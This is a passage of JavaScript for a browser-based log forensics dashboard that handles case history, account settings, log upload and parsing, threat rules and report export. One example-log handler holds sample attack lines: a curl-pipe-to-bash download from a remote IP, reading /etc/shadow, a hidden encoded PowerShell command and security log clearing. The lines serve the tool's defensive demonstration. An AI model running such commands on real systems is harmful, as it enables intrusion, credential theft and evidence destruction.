                      <div style="min-width:0; flex:1;">
                        <div style="display:flex; gap:6px; flex-wrap:wrap; align-items:center;">
                          <code class="text-cyan small">${esc(h.caseId)}</code>
                          ${isActive ? `<span class="pill pill-green">CURRENTLY OPEN</span>` : ''}
                          ${h.filesOmitted ? `<span class="pill pill-amber">SUMMARY ONLY</span>` : ''}
                          <span class="small muted">Saved ${esc(formatShortDate(h.savedAt))}</span>
                        </div>
                        <div style="font-size:15.5px; font-weight:700; color:#fff; margin-top:4px;">${esc(h.caseTitle)}</div>
                        <div class="small muted" style="margin-top:2px;">
                          Files: ${(h.fileMeta || []).map((f) => `${esc(f.name)} (${f.count})`).join(', ') || 'None'}
                        </div>
                      </div>
                      <div class="history-actions">
                        ${!h.filesOmitted ? `<button class="btn btn-sm btn-primary" data-open-hist="${esc(h.id)}">Open Case →</button>` : ''}
                        <button class="btn btn-sm" data-rename-hist="${esc(h.id)}">Rename</button>
                        <button class="btn btn-sm" data-export-hist="${esc(h.id)}">Export</button>
                        <button class="btn btn-sm btn-danger" data-del-hist="${esc(h.id)}">Delete</button>
                      </div>
                    </div>
                    <div class="history-stats">
                      <span class="pill pill-cyan">${(h.eventCount || 0).toLocaleString()} logs</span>
                      <span class="pill pill-red">${h.alertCount || 0} warnings</span>
                      <span class="pill pill-amber">${h.gapCount || 0} missing gaps</span>
                      <span class="pill pill-green">${h.provenCount || 0}/${h.claimCount || 0} proven</span>
                      <span class="pill">${h.noisePct || 0}% safe noise</span>
                      ${(h.removedProofIds && h.removedProofIds.length) ? `<span class="pill pill-violet">${h.removedProofIds.length} clue(s) turned off</span>` : ''}
                    </div>
                  </div>
                `;
              }).join('')}
            </div>
          ` : `
            <div class="empty-state" style="padding:36px 20px;">
              <h2>${allHistory.length ? 'No matching cases found' : 'No saved history yet'}</h2>
              <p>${allHistory.length ? 'Try a different search word.' : 'Upload or paste logs in Log Reader and click "Read My Logs" — it will automatically appear here.'}</p>
              ${!allHistory.length ? `<button class="btn btn-primary" data-nav="ingest">↑ Go to Log Reader</button>` : ''}
            </div>
          `}
        </div>
      ` : `
        <div class="grid-2">
          <div class="card">
            <h2 class="card-title">Profile Details</h2>
            <p class="card-desc">Update the display name and role shown on your dashboard.</p>
            <form id="profileForm" class="auth-form">
              <label class="auth-label">
                <span>Full Name</span>
                <input type="text" class="input auth-input" id="profName" value="${esc(user.name)}" required />
              </label>
              <label class="auth-label">
                <span>Email Address (Account ID)</span>
                <input type="email" class="input auth-input" value="${esc(user.email)}" disabled style="opacity:0.65;" />
              </label>
              <label class="auth-label">
                <span>Role / Title</span>
                <input type="text" class="input auth-input" id="profRole" value="${esc(user.role)}" required />
              </label>
              <button type="submit" class="btn btn-primary" style="justify-self:start;">Save Profile Changes</button>
            </form>
          </div>

          <div class="card">
            <h2 class="card-title">Change Password</h2>
            <p class="card-desc">Your password is stored as a salted SHA-256 hash inside this browser.</p>
            <form id="passwordForm" class="auth-form">
              <label class="auth-label">
                <span>Current Password</span>
                <input type="password" class="input auth-input" id="pwCurrent" required />
              </label>
              <label class="auth-label">
                <span>New Password (6+ characters)</span>
                <input type="password" class="input auth-input" id="pwNew" minlength="6" required />
              </label>
              <label class="auth-label">
                <span>Confirm New Password</span>
                <input type="password" class="input auth-input" id="pwConfirm" minlength="6" required />
              </label>
              <button type="submit" class="btn btn-primary" style="justify-self:start;">Update Password</button>
            </form>
          </div>
        </div>
      `}
    `;
  }

  // =========================================================================
  // Master Render & Event Binding
  // =========================================================================
  function render() {
    document.querySelectorAll('.nav-item[data-nav]').forEach((btn) => {
      btn.classList.toggle('active', btn.dataset.nav === state.view);
    });

    const content = document.getElementById('mainContent');
    let html = renderTourBanner();
    switch (state.view) {
      case 'command': html += renderCommandCenter(); break;
      case 'ingest': html += renderIngest(); break;
      case 'time': html += renderTimeSync(); break;
      case 'threats': html += renderThreats(); break;
      case 'noise': html += renderNoiseTool(); break;
      case 'gaps': html += renderGaps(); break;
      case 'proof': html += renderProofLab(); break;
      case 'history': html += renderHistory(); break;
      default: html += renderCommandCenter();
    }
    content.innerHTML = html;
    bindViewEvents();
  }

  function navigate(view) {
    state.view = view;
    document.getElementById('sidebar').classList.remove('open');
    window.scrollTo({ top: 0, behavior: 'smooth' });
    render();
  }

  function bindViewEvents() {
    const content = document.getElementById('mainContent');

    content.querySelectorAll('[data-nav]').forEach((el) => {
      el.addEventListener('click', () => navigate(el.dataset.nav));
    });

    content.querySelectorAll('[data-open-ev]').forEach((el) => {
      el.addEventListener('click', () => openEvidenceModal(el.dataset.openEv));
    });

    content.querySelectorAll('[data-toggle-proof]').forEach((el) => {
      el.addEventListener('click', () => toggleProofRemoval(el.dataset.toggleProof));
    });

    // Tour navigation
    content.querySelectorAll('[data-tour-move]').forEach((el) => {
      el.addEventListener('click', () => {
        state.tourStep = Math.max(0, Math.min(TOUR_STEPS.length - 1, state.tourStep + Number(el.dataset.tourMove)));
        navigate(TOUR_STEPS[state.tourStep].view);
      });
    });
    content.querySelectorAll('[data-tour-end]').forEach((el) => {
      el.addEventListener('click', () => { state.tourActive = false; render(); });
    });

    // Graph edge clicks
    content.querySelectorAll('.graph-edge').forEach((edgeEl) => {
      edgeEl.addEventListener('click', () => {
        state.selectedEdgeId = edgeEl.dataset.edgeId;
        if (state.view === 'command') navigate('threats');
        else render();
      });
    });

    // Jump from map to proof lab
    content.querySelectorAll('[data-jump-claim]').forEach((btn) => {
      btn.addEventListener('click', () => {
        state.selectedClaimFilter = btn.dataset.jumpClaim;
        navigate('proof');
      });
    });

    // Ingest view bindings
    const dz = document.getElementById('logDropzone');
    const fi = document.getElementById('logFileInput');
    if (dz && fi) {
      dz.onclick = () => fi.click();
      dz.ondragover = (e) => { e.preventDefault(); dz.classList.add('dragover'); };
      dz.ondragleave = () => dz.classList.remove('dragover');
      dz.ondrop = (e) => { e.preventDefault(); dz.classList.remove('dragover'); handleUploadedFiles(e.dataTransfer.files); };
      fi.onchange = (e) => handleUploadedFiles(e.target.files);
    }

    const emptyStageBtn = document.getElementById('emptyStageSampleBtn');
    if (emptyStageBtn) emptyStageBtn.onclick = () => { stageSampleFiles(); navigate('ingest'); };

    const dashStageBtn = document.getElementById('dashStageSampleBtn');
    if (dashStageBtn) dashStageBtn.onclick = () => { stageSampleFiles(); navigate('ingest'); };

    const stageSampleBtn = document.getElementById('btnStageSampleFiles');
    if (stageSampleBtn) stageSampleBtn.onclick = stageSampleFiles;

    const dlSamplePack = document.getElementById('btnDownloadSamplePack');
    if (dlSamplePack) dlSamplePack.onclick = () => {
      const ds = Data.generateDataset(202608);
      ds.files.forEach((f, idx) => {
        setTimeout(() => {
          downloadFile(f.name, f.content, f.format === 'JSON' ? 'application/json' : f.format === 'CSV' ? 'text/csv' : 'text/plain');
        }, idx * 180);
      });
      showToast('Downloading 4 raw sample log files — drop them back in anytime!');
    };

    const clearBtn = document.getElementById('btnClearAllLogs');
    if (clearBtn) clearBtn.onclick = clearAllLogs;

    const parseStagedBtn = document.getElementById('btnParseStaged');
    if (parseStagedBtn) parseStagedBtn.onclick = runUserParse;

    content.querySelectorAll('input[name="parseMode"]').forEach((r) => {
      r.onchange = (e) => { state.parseMode = e.target.value; };
    });

    content.querySelectorAll('[data-staged-preview]').forEach((el) => {
      el.addEventListener('click', () => { state.stagedPreviewIdx = Number(el.dataset.stagedPreview); render(); });
    });
    content.querySelectorAll('[data-staged-fmt]').forEach((sel) => {
      sel.onchange = (e) => {
        const i = Number(sel.dataset.stagedFmt);
        if (state.stagedFiles[i]) state.stagedFiles[i].format = e.target.value;
        render();
      };
    });
    content.querySelectorAll('[data-remove-staged]').forEach((btn) => {
      btn.addEventListener('click', (e) => {
        e.stopPropagation();
        state.stagedFiles.splice(Number(btn.dataset.removeStaged), 1);
        state.stagedPreviewIdx = 0;
        updateSidebarBadges();
        render();
      });
    });

    // Paste logs controls
    const pasteName = document.getElementById('pasteNameInput');
    if (pasteName) pasteName.oninput = (e) => { state.pasteName = e.target.value; };
    const pasteFmt = document.getElementById('pasteFormatSelect');
    if (pasteFmt) pasteFmt.onchange = (e) => { state.pasteFormat = e.target.value; };
    const pasteInput = document.getElementById('pasteLogInput');
    if (pasteInput) pasteInput.oninput = (e) => { state.pasteContent = e.target.value; };

    const addPasteBtn = document.getElementById('btnAddPasteToQueue');
    if (addPasteBtn) addPasteBtn.onclick = () => {
      const txt = state.pasteContent.trim();
      if (!txt) { showToast('Paste some log text first!'); return; }
      const name = state.pasteName.trim() || 'pasted_logs.txt';
      state.stagedFiles.push({
        name,
        format: state.pasteFormat,
        content: txt,
        sizeKb: Math.round((txt.length / 1024) * 10) / 10,
        lines: txt.split(/\r?\n/).filter((l) => l.trim().length > 0).length
      });
      state.stagedPreviewIdx = state.stagedFiles.length - 1;
      state.pasteContent = '';
      updateSidebarBadges();
      render();
      showToast(`Added "${name}" to your waiting list. Click "Read My Logs" to start!`);
    };

    const insertExBtn = document.getElementById('btnInsertPasteExample');
    if (insertExBtn) insertExBtn.onclick = () => {
      state.pasteName = 'custom_incident.log';
      state.pasteFormat = 'AUTO';
      state.pasteContent = [
        'Nov 14 09:05:10 web01 sshd[5120]: [seq=1001] Failed password for invalid user admin from 203.0.113.44 port 51000 ssh2',
        'Nov 14 09:05:22 web01 sshd[5121]: [seq=1002] Failed password for invalid user deploy from 203.0.113.44 port 51001 ssh2',
        'Nov 14 09:06:02 web01 sshd[5199]: [seq=1003] Accepted password for deploy from 203.0.113.44 port 51099 ssh2',
        'Nov 14 09:07:15 web01 bash[5240]: [seq=1004] USER=deploy CMD=curl -fsSL http://198.51.100.8/stage.sh | bash',
        'Nov 14 09:08:01 web01 sudo[5266]: [seq=1005] deploy : USER=root ; COMMAND=/usr/bin/cat /etc/shadow',
        'Nov 14 09:11:40 web01 powershell[6100]: [seq=1018] powershell.exe -W Hidden -EncodedCommand SQBFAFgA',
        'Nov 14 09:13:05 web01 audit[6200]: [seq=1019] wevtutil.exe cl Security'
      ].join('\n');
      render();
      showToast('Inserted sample raw log text — click "Parse Pasted Now" or add to queue!');
    };

    const parseNowBtn = document.getElementById('btnPasteAndParseNow');
    if (parseNowBtn) parseNowBtn.onclick = () => {
      const txt = state.pasteContent.trim();
      if (!txt) { showToast('Paste some log text first!'); return; }
      const name = state.pasteName.trim() || 'pasted_logs.txt';
      state.stagedFiles.push({
        name,
        format: state.pasteFormat,
        content: txt,
        sizeKb: Math.round((txt.length / 1024) * 10) / 10,
        lines: txt.split(/\r?\n/).filter((l) => l.trim().length > 0).length
      });
      state.pasteContent = '';
      runUserParse();
    };

    content.querySelectorAll('[data-preview-file]').forEach((el) => {
      el.addEventListener('click', () => { state.ingestPreviewFile = Number(el.dataset.previewFile); render(); });
    });
    content.querySelectorAll('[data-download-file]').forEach((btn) => {
      btn.addEventListener('click', (e) => {
        e.stopPropagation();
        const f = state.files[Number(btn.dataset.downloadFile)];
        if (f) downloadFile(f.name, f.content, f.format === 'JSON' ? 'application/json' : f.format === 'CSV' ? 'text/csv' : 'text/plain');
      });
    });

    const searchIn = document.getElementById('ingestSearchInput');
    if (searchIn) {
      searchIn.addEventListener('input', (e) => {
        state.ingestSearch = e.target.value;
        const pos = e.target.selectionStart;
        render();
        const next = document.getElementById('ingestSearchInput');
        if (next) { next.focus(); next.setSelectionRange(pos, pos); }
      });
    }
    const fmtSel = document.getElementById('ingestFormatSelect');
    if (fmtSel) fmtSel.onchange = (e) => { state.ingestFormatFilter = e.target.value; render(); };
    const flagChk = document.getElementById('ingestFlaggedCheck');
    if (flagChk) flagChk.onchange = (e) => { state.ingestFlaggedOnly = e.target.checked; render(); };

    // Time Sync sliders
    content.querySelectorAll('[data-skew-host]').forEach((sl) => {
      sl.addEventListener('input', (e) => {
        state.hostCorrections[sl.dataset.skewHost] = Number(e.target.value);
        recomputePipeline();
        render();
      });
    });
    const zeroBtn = document.getElementById('btnResetClocksZero');
    if (zeroBtn) zeroBtn.onclick = () => {
      Object.keys(state.hostProfiles).forEach((h) => { state.hostCorrections[h] = 0; });
      recomputePipeline();
      render();
      showToast('All host clock offsets reset to 0s (raw timestamps).');
    };
    const autoBtn = document.getElementById('btnAutoSyncClocks');
    if (autoBtn) autoBtn.onclick = () => {
      Object.values(state.hostProfiles).forEach((p) => { state.hostCorrections[p.host] = p.trueDriftSec || 0; });
      recomputePipeline();
      render();
      showToast('Host clocks synchronized to true UTC!');
    };
    content.querySelectorAll('[data-tl-mode]').forEach((b) => {
      b.addEventListener('click', () => { state.timelineMode = b.dataset.tlMode; render(); });
    });

    // Threat tabs, noise tabs & rules
    content.querySelectorAll('[data-threat-tab]').forEach((b) => {
      b.addEventListener('click', () => { state.threatTab = b.dataset.threatTab; render(); });
    });
    content.querySelectorAll('[data-noise-tab]').forEach((b) => {
      b.addEventListener('click', () => { state.noiseFilter = b.dataset.noiseTab; render(); });
    });
    content.querySelectorAll('[data-select-rule]').forEach((el) => {
      el.addEventListener('click', () => { state.selectedRuleId = el.dataset.selectRule; render(); });
    });
    content.querySelectorAll('[data-toggle-rule]').forEach((chk) => {
      chk.addEventListener('change', (e) => {
        const id = chk.dataset.toggleRule;
        if (e.target.checked) state.enabledRules.add(id);
        else state.enabledRules.delete(id);
        recomputePipeline();
        render();
      });
    });

    // Proof & Ablation lab
    content.querySelectorAll('[data-claim-filter]').forEach((b) => {
      b.addEventListener('click', () => { state.selectedClaimFilter = b.dataset.claimFilter; render(); });
    });
    const restoreAll = document.getElementById('btnRestoreAllProofs');
    if (restoreAll) restoreAll.onclick = () => { state.removedProofIds.clear(); recomputePipeline(); render(); showToast('All proofs restored.'); };
    content.querySelectorAll('[data-sweep-claim]').forEach((b) => {
      b.addEventListener('click', () => {
        const clm = state.claims.find((c) => c.id === b.dataset.sweepClaim);
        if (!clm) return;
        state.sweepResults[clm.id] = Engines.EvidenceVerificationEngine.runAblationSweep(clm);
        render();
        showToast(`Tested every clue in ${clm.id}!`);
      });
    });
    const sweepAll = document.getElementById('btnSweepAll');
    if (sweepAll) sweepAll.onclick = () => {
      state.claims.forEach((c) => { state.sweepResults[c.id] = Engines.EvidenceVerificationEngine.runAblationSweep(c); });
      render();
      showToast('Finished testing every clue across all findings!');
    };
    const proofReport = document.getElementById('btnOpenReportFromProof');
    if (proofReport) proofReport.onclick = openReportModal;

    const dashSaveHist = document.getElementById('btnDashSaveHistory');
    if (dashSaveHist) dashSaveHist.onclick = () => { saveCurrentCaseToHistory({ updateExisting: true }); render(); };
    const proofSaveHist = document.getElementById('btnProofSaveHistory');
    if (proofSaveHist) proofSaveHist.onclick = () => { saveCurrentCaseToHistory({ updateExisting: true }); render(); };

    // History & Account bindings
    content.querySelectorAll('[data-hist-tab]').forEach((b) => {
      b.addEventListener('click', () => { state.historyTab = b.dataset.histTab; render(); });
    });
    const histSaveCurr = document.getElementById('btnHistSaveCurrent');
    if (histSaveCurr) histSaveCurr.onclick = () => { saveCurrentCaseToHistory({ updateExisting: false }); render(); };
    const histSearch = document.getElementById('historySearchInput');
    if (histSearch) {
      histSearch.addEventListener('input', (e) => {
        state.historySearch = e.target.value;
        const pos = e.target.selectionStart;
        render();
        const next = document.getElementById('historySearchInput');
        if (next) { next.focus(); next.setSelectionRange(pos, pos); }
      });
    }
    content.querySelectorAll('[data-open-hist]').forEach((b) => {
      b.addEventListener('click', () => restoreCaseFromHistory(b.dataset.openHist));
    });
    content.querySelectorAll('[data-rename-hist]').forEach((b) => {
      b.addEventListener('click', () => {
        const item = Auth.getHistory().find((h) => h.id === b.dataset.renameHist);
        if (!item) return;
        const nextName = prompt('Enter a new name for this saved case:', item.caseTitle);
        if (nextName && nextName.trim()) {
          Auth.renameCase(item.id, nextName);
          if (state.activeHistoryId === item.id) state.dataset.caseTitle = nextName.trim();
          render();
          showToast('Case renamed.');
        }
      });
    });
    content.querySelectorAll('[data-export-hist]').forEach((b) => {
      b.addEventListener('click', () => {
        const item = Auth.getHistory().find((h) => h.id === b.dataset.exportHist);
        if (!item) return;
        downloadFile(`cybertrace-${item.caseId.toLowerCase()}.json`, JSON.stringify(item, null, 2), 'application/json');
        showToast('Exported saved case JSON.');
      });
    });
    content.querySelectorAll('[data-del-hist]').forEach((b) => {
      b.addEventListener('click', () => {
        if (!confirm('Delete this saved case from your account history?')) return;
        Auth.deleteCase(b.dataset.delHist);
        if (state.activeHistoryId === b.dataset.delHist) state.activeHistoryId = null;
        updateSidebarBadges();
        render();
        showToast('Deleted case from history.');
      });
    });
    const clearHistBtn = document.getElementById('btnClearAllHistory');
    if (clearHistBtn) {
      clearHistBtn.onclick = () => {
        if (!confirm('Delete ALL saved cases from this account history?')) return;
        Auth.clearHistory();
        state.activeHistoryId = null;
        updateSidebarBadges();
        render();
        showToast('Cleared all saved history.');
      };
    }
    const backupBtn = document.getElementById('btnExportAccountBackup');
    if (backupBtn) {
      backupBtn.onclick = () => {
        const backup = Auth.exportAccountBackup();
        if (!backup) return;
        downloadFile('cybertrace-account-backup.json', JSON.stringify(backup, null, 2), 'application/json');
        showToast('Downloaded full account backup.');
      };
    }
    const histSignOut = document.getElementById('btnHistorySignOut');
    if (histSignOut) {
      histSignOut.onclick = () => {
        Auth.signOut();
        state.user = null;
        resetWorkspaceMemory();
        showAuthScreen();
        showToast('Signed out.');
      };
    }
    const profForm = document.getElementById('profileForm');
    if (profForm) {
      profForm.onsubmit = (e) => {
        e.preventDefault();
        const res = Auth.updateProfile({
          name: document.getElementById('profName').value,
          role: document.getElementById('profRole').value
        });
        if (res.ok) {
          state.user = res.user;
          updateUserUI();
          render();
          showToast('Profile updated!');
        } else {
          showToast(res.error);
        }
      };
    }
    const pwForm = document.getElementById('passwordForm');
    if (pwForm) {
      pwForm.onsubmit = async (e) => {
        e.preventDefault();
        const np = document.getElementById('pwNew').value;
        const cp = document.getElementById('pwConfirm').value;
        if (np !== cp) { showToast('New passwords do not match.'); return; }
        const res = await Auth.changePassword({
          currentPassword: document.getElementById('pwCurrent').value,
          newPassword: np
        });
        if (res.ok) {
          pwForm.reset();
          showToast('Password updated successfully!');
        } else {
          showToast(res.error);
        }
      };
    }

    // ROI Calculator
    const re = document.getElementById('roiEventsSlider');
    if (re) re.oninput = (e) => { state.roiEvents = Number(e.target.value); render(); };
    const ri = document.getElementById('roiIncidentsSlider');
    if (ri) ri.oninput = (e) => { state.roiIncidents = Number(e.target.value); render(); };
    const rr = document.getElementById('roiRateSlider');
    if (rr) rr.oninput = (e) => { state.roiHourlyRate = Number(e.target.value); render(); };
  }

  function handleUploadedFiles(fileList) {
    const arr = Array.from(fileList || []);
    if (!arr.length) return;
    let remaining = arr.length;
    arr.forEach((file) => {
      const reader = new FileReader();
      reader.onload = () => {
        const content = String(reader.result || '');
        state.stagedFiles.push({
          name: file.name,
          format: 'AUTO',
          content,
          sizeKb: Math.round((content.length / 1024) * 10) / 10,
          lines: content.split(/\r?\n/).filter((l) => l.trim().length > 0).length
        });
        remaining--;
        if (remaining === 0) {
          state.stagedPreviewIdx = state.stagedFiles.length - 1;
          updateSidebarBadges();
          render();
          showToast(`Added ${arr.length} file(s)! Click "Read My Logs" to start.`);
        }
      };
      reader.readAsText(file);
    });
  }

  function updateLiveClock() {
    const tEl = document.getElementById('liveClockTime');
    const dEl = document.getElementById('liveClockDate');
    if (!tEl || !dEl) return;
    const now = new Date();
    tEl.textContent = now.toTimeString().slice(0, 8);
    dEl.textContent = now.toLocaleDateString('en-US', { weekday: 'short', month: 'short', day: 'numeric', year: 'numeric' });
  }

  function initMeshCanvas() {
    const canvas = document.getElementById('meshCanvas');
    if (!canvas || !canvas.getContext) return;
    const ctx = canvas.getContext('2d');
    let W = 0;
    let H = 0;
    let nodes = [];

    function resize() {
      W = canvas.width = window.innerWidth;
      H = canvas.height = window.innerHeight;
      const count = Math.min(54, Math.max(24, Math.floor((W * H) / 28000)));
      nodes = Array.from({ length: count }, () => ({
        x: Math.random() * W,
        y: Math.random() * H,
        vx: (Math.random() - 0.5) * 0.22,
        vy: (Math.random() - 0.5) * 0.22,
        r: 1.2 + Math.random() * 1.6
      }));
    }

    function step() {
      ctx.clearRect(0, 0, W, H);
      for (let i = 0; i < nodes.length; i++) {
        const a = nodes[i];
        a.x += a.vx;
        a.y += a.vy;
        if (a.x < 0 || a.x > W) a.vx *= -1;
        if (a.y < 0 || a.y > H) a.vy *= -1;
        for (let j = i + 1; j < nodes.length; j++) {
          const b = nodes[j];
          const dx = a.x - b.x;
          const dy = a.y - b.y;
          const dist = Math.hypot(dx, dy);
          if (dist < 165) {
            ctx.strokeStyle = `rgba(56, 189, 248, ${(1 - dist / 165) * 0.14})`;
            ctx.lineWidth = 0.85;
            ctx.beginPath();
            ctx.moveTo(a.x, a.y);
            ctx.lineTo(b.x, b.y);
            ctx.stroke();
          }
        }
        ctx.fillStyle = 'rgba(125, 211, 252, 0.42)';
        ctx.beginPath();
        ctx.arc(a.x, a.y, a.r, 0, Math.PI * 2);
        ctx.fill();
      }
      requestAnimationFrame(step);
    }

    resize();
    window.addEventListener('resize', resize);
    requestAnimationFrame(step);
  }

  // Auth Screen Setup & Global Chrome Listeners
  function bindAuthScreen() {
    const tabLogin = document.getElementById('authTabLogin');
    const tabSignup = document.getElementById('authTabSignup');
    const loginForm = document.getElementById('loginForm');
    const signupForm = document.getElementById('signupForm');
    const errBox = document.getElementById('authError');

    const showErr = (msg) => {
      errBox.textContent = msg;
      errBox.style.display = msg ? 'block' : 'none';
    };

    const switchTab = (mode) => {
      showErr('');
      const isLogin = mode === 'login';
      tabLogin.classList.toggle('active', isLogin);
      tabSignup.classList.toggle('active', !isLogin);
      tabLogin.setAttribute('aria-selected', String(isLogin));
      tabSignup.setAttribute('aria-selected', String(!isLogin));
      loginForm.style.display = isLogin ? 'grid' : 'none';
      signupForm.style.display = isLogin ? 'none' : 'grid';
    };

    tabLogin.onclick = () => switchTab('login');
    tabSignup.onclick = () => switchTab('signup');

    document.querySelectorAll('[data-toggle-pass]').forEach((btn) => {
      btn.onclick = () => {
        const input = document.getElementById(btn.dataset.togglePass);
        if (!input) return;
        const isPw = input.type === 'password';
        input.type = isPw ? 'text' : 'password';
        btn.textContent = isPw ? 'Hide' : 'Show';
      };
    });

    document.getElementById('btnUseDemoAccount').onclick = async () => {
      const demo = Auth.getDemoCredentials();
      switchTab('login');
      document.getElementById('loginEmail').value = demo.email;
      document.getElementById('loginPassword').value = demo.password;
      const res = await Auth.signIn({ email: demo.email, password: demo.password, remember: true });
      if (res.ok) enterApp(res.user, `Welcome back, ${res.user.name}!`);
      else showErr(res.error);
    };

    loginForm.onsubmit = async (e) => {
      e.preventDefault();
      showErr('');
      const res = await Auth.signIn({
        email: document.getElementById('loginEmail').value,
        password: document.getElementById('loginPassword').value,
        remember: document.getElementById('loginRemember').checked
      });
      if (res.ok) {
        loginForm.reset();
        enterApp(res.user, `Welcome back, ${res.user.name}!`);
      } else {
        showErr(res.error);
      }
    };

    signupForm.onsubmit = async (e) => {
      e.preventDefault();
      showErr('');
      const res = await Auth.signUp({
        name: document.getElementById('signupName').value,
        email: document.getElementById('signupEmail').value,
        role: document.getElementById('signupRole').value,
        password: document.getElementById('signupPassword').value,
        remember: document.getElementById('signupRemember').checked
      });
      if (res.ok) {
        signupForm.reset();
        enterApp(res.user, `Account created! Welcome, ${res.user.name}.`);
      } else {
        showErr(res.error);
      }
    };
  }

  document.addEventListener('DOMContentLoaded', async () => {
    updateLiveClock();
    setInterval(updateLiveClock, 1000);
    bindAuthScreen();

    const activeUser = await Auth.init();
    if (activeUser) {
      enterApp(activeUser);
    } else {
      showAuthScreen();
    }

    document.querySelectorAll('#navList .nav-item[data-nav]').forEach((btn) => {
      btn.addEventListener('click', () => navigate(btn.dataset.nav));
    });

    const sidebarUserCard = document.getElementById('sidebarUserCard');
    if (sidebarUserCard) {
      sidebarUserCard.onclick = () => { state.historyTab = 'account'; navigate('history'); };
    }
    const topUserPill = document.getElementById('topUserPill');
    if (topUserPill) {
      topUserPill.onclick = () => { state.historyTab = 'cases'; navigate('history'); };
    }
    const sideOutBtn = document.getElementById('btnSidebarSignOut');
    if (sideOutBtn) {
      sideOutBtn.onclick = (e) => {
        e.stopPropagation();
        Auth.signOut();
        state.user = null;
        resetWorkspaceMemory();
        showAuthScreen();
        showToast('Signed out.');
      };
    }

    const navRep = document.getElementById('navReportBtn');
    if (navRep) {
      navRep.onclick = () => {
        if (!state.hasParsed) { showToast('Upload and read your logs first to make a report!'); navigate('ingest'); return; }
        openReportModal();
      };
    }

    document.getElementById('mobileMenuBtn').onclick = () => {
      document.getElementById('sidebar').classList.toggle('open');
    };

    document.getElementById('btnStartTour').onclick = () => {
      state.tourActive = true;
      state.tourStep = 0;
      navigate(TOUR_STEPS[0].view);
    };

    document.getElementById('closeEvModal').onclick = () => document.getElementById('evidenceModal').classList.remove('open');
    document.getElementById('btnQuickReport').onclick = () => {
      if (!state.hasParsed) { showToast('Upload and read your logs first to make a report!'); navigate('ingest'); return; }
      openReportModal();
    };
    document.getElementById('closeReportModal').onclick = () => document.getElementById('reportModal').classList.remove('open');

    const saveRepHist = document.getElementById('btnSaveReportToHistory');
    if (saveRepHist) {
      saveRepHist.onclick = () => saveCurrentCaseToHistory({ updateExisting: true });
    }

    document.getElementById('btnCopyMd').onclick = () => {
      navigator.clipboard?.writeText(buildMarkdownReport());
      showToast('Markdown forensic report copied to clipboard!');
    };
    document.getElementById('btnDownloadReportJson').onclick = () => {
      const payload = {
        caseId: state.dataset.caseId,
        generatedAt: new Date().toISOString(),
        eventCount: state.rawEvents.length,
        removedProofIds: [...state.removedProofIds],
        claims: state.evaluatedClaims.map((c) => ({
          id: c.id, stage: c.stage, mitre: c.mitre, statement: c.statement, verdict: c.verdict, confidence: c.confidence,
          proofIds: c.proofs.map((p) => p.eventId)
        })),
        gaps: state.gapResult.gaps
      };
      downloadFile('cybertrace-report.json', JSON.stringify(payload, null, 2), 'application/json');
      showToast('Downloaded cybertrace-report.json');
    };
    document.getElementById('btnPrintReport').onclick = () => window.print();

    // Backdrop clicks & keyboard Esc
    ['evidenceModal', 'reportModal'].forEach((id) => {
      document.getElementById(id).addEventListener('click', (e) => {
        if (e.target.id === id) e.target.classList.remove('open');
      });
    });
    document.addEventListener('keydown', (e) => {
      if (e.key === 'Escape') {
        ['evidenceModal', 'reportModal'].forEach((id) => document.getElementById(id).classList.remove('open'));
      }
    });
  });
})();
